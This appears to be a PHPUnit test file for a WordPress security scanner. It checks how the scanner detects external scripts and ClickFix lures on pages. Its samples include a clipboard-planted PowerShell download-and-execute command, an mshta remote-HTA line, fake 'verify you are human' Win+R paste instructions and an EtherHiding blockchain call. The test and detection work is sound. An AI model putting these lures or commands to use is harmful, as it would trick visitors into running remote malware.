<?php
declare(strict_types=1);

namespace Tests\Unit;

use DracoInsomnis\Guardia\PageScripts as P;
use PHPUnit\Framework\TestCase;

/** What the home page sends a visitor (docs/adr/0011): external code and the marks of ClickFix. */
final class GuardiaPageScriptsTest extends TestCase
{
    public function test_external_scripts_and_hosts(): void
    {
        $html = '<script src="/wp-includes/js/jquery.js"></script><script src="https://www.example.com/a.js"></script>'
            . '<script async src="//cdn.evil.example/x.js?v=1"></script><script src=\'https://www.googletagmanager.com/gtag/js?id=G-1\'></script>'
            . '<script src="https://cdn.evil.example/x.js?v=1"></script><script>var a=1;</script>';
        $ext = P::external($html, ['example.com']);
        $this->assertSame(['https://cdn.evil.example/x.js?v=1', 'https://www.googletagmanager.com/gtag/js?id=G-1'], array_column($ext, 'url'), 'own and relative files are left out; each address once');
        $this->assertSame(['cdn.evil.example', 'www.googletagmanager.com'], P::hosts($html, ['example.com']));
        $this->assertSame('var a=1;', P::inline($html));
    }

    /** @return array<string, array{0: string, 1: list<string>}> */
    public static function pages(): array
    {
        return [
            'clipboard + powershell' => ['navigator.clipboard.writeText("powershell -w hidden -c iwr https://x.example/p|iex")', [P::CLIPBOARD]],
            'execCommand + mshta' => ['t.value="mshta https://x.example/a.hta";document.execCommand("copy")', [P::CLIPBOARD]],
            'run box, English' => ['<div>Verify you are human</div><ol><li>Press <b>Windows</b> + <b>R</b></li><li>Press Ctrl + V</li><li>Press Enter</li></ol>', [P::RUN_BOX]],
            'run box, Spanish' => ['<p>Verificación: no soy un robot. Pulsa la tecla Windows + R, pega con Ctrl+V y pulsa Intro.</p>', [P::RUN_BOX]],
            'etherhiding' => ['fetch("https://bsc-dataseed1.binance.org/",{method:"POST",body:JSON.stringify({method:"eth_call",params:[{to:"0x1"}]})})', [P::BLOCKCHAIN]],
            'all three' => ['navigator.clipboard.writeText("cmd /c start x");"Verify you are human: Win+R then Ctrl+V";"eth_call" + "bsc-dataseed"', [P::CLIPBOARD, P::RUN_BOX, P::BLOCKCHAIN]],
        ];
    }

    /** @param list<string> $marks */
    #[\PHPUnit\Framework\Attributes\DataProvider('pages')]
    public function test_clickfix_marks(string $text, array $marks): void
    {
        $this->assertSame($marks, P::clickfix($text));
    }

    /** @return array<string, array{0: string}> */
    public static function ordinary(): array
    {
        return [
            'copy button' => ['<button onclick="navigator.clipboard.writeText(location.href)">Copy link</button>'],
            'tech blog' => ['<p>To open the Run box press Windows + R and type regedit.</p>'],
            'captcha form' => ['<div class="g-recaptcha"></div><p>Verify you are human before sending.</p>'],
            'powershell tutorial' => ['<pre>powershell Get-ChildItem</pre><p>Paste it in a terminal.</p>'],
            'web3 without chain node' => ['provider.request({method:"eth_call"})'],
        ];
    }

    #[\PHPUnit\Framework\Attributes\DataProvider('ordinary')]
    public function test_ordinary_pages_have_no_marks(string $text): void
    {
        $this->assertSame([], P::clickfix($text));
    }

    public function test_what_these_findings_offer(): void
    {
        $r = \DracoInsomnis\Guardia\Remediation::class;
        $d = \DracoInsomnis\Guardia\Diff::class;
        $this->assertSame([], $r::allowed($d::PAGE, '', $d::PRESENT, $r::NONE), 'a page finding is fixed where it comes from');
        $this->assertSame([$r::ACCEPT], $r::acceptance($d::PAGE, '', $d::PRESENT, $r::NONE));
        $marks = \DracoInsomnis\Guardia\Inject::MARKS . 'abc';
        $this->assertSame([], $r::allowed($d::DB, $marks, $d::PRESENT, $r::NONE), 'ClickFix marks alone: nothing to take out');
        $this->assertSame([$r::ACCEPT], $r::acceptance($d::DB, $marks, $d::PRESENT, $r::NONE));
        $this->assertContains($r::CLEAN_DB, $r::allowed($d::DB, str_repeat('a', 64), $d::PRESENT, $r::NONE), 'injected fragments are cleaned as before');
        $this->assertSame([$r::REPLACE_PLUGIN, $r::RESTORE, $r::DELETE], array_values(array_unique(array_merge($r::allowed($d::THEME_FILE, 'modified:abc', $d::PRESENT, $r::NONE), [$r::RESTORE, $r::DELETE]))));
        $this->assertContains($r::QUARANTINE, $r::allowed($d::THEME_FILE, 'own:abc', $d::PRESENT, $r::NONE));
    }

    public function test_own_hosts(): void
    {
        $this->assertTrue(P::isOwn('www.example.com', ['example.com']));
        $this->assertTrue(P::isOwn('EXAMPLE.com', ['www.example.com']));
        $this->assertFalse(P::isOwn('example.com.evil.example', ['example.com']));
    }
}
